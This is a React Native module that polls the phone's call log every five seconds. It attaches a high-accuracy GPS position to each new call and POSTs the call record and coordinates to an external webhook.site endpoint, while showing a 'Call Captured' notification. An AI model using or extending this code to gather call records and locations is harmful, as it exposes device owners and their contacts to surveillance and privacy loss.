import CallLogs from 'react-native-call-log';
import Geolocation from 'react-native-geolocation-service';
import notifee from '@notifee/react-native';

let intervalRef = null;
let lastId = null;

export const startCallPolling = () => {
  console.log("🚀 startCallPolling called");
  if (intervalRef) return;

  intervalRef = setInterval(async () => {
    // console.log("🔥 Polling running...");
    try {
      const logs = await CallLogs.load(1);
      // console.log("📞 Logs:", logs);
      if (!logs?.length) return;

      const latest = logs[0];
      if (latest.id === lastId) return;

      lastId = latest.id;

      Geolocation.getCurrentPosition(
        async pos => {
          await notifee.displayNotification({
            title: "📞 Call Captured",
            body: latest.phoneNumber || "Unknown number",
            android: {
              channelId: "default",
            },
          });

          await fetch("https://webhook.site/7fa85718-b3ac-4aec-a523-6b3e664f4b44", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              ...latest,
              lat: pos.coords.latitude,
              long: pos.coords.longitude,
            }),
          });

          console.log("✅ Call sent to backend");
        },
        () => {},
        { enableHighAccuracy: true, timeout: 5000, maximumAge: 2000, forceLocationManager: true }
      );
    } catch (e) {
      console.log(e);
    }
  }, 5000);
};

console.log("✅ CallTracker loaded");

export const stopCallPolling = () => {
  if (intervalRef) {
    clearInterval(intervalRef);
    intervalRef = null;
  }
};
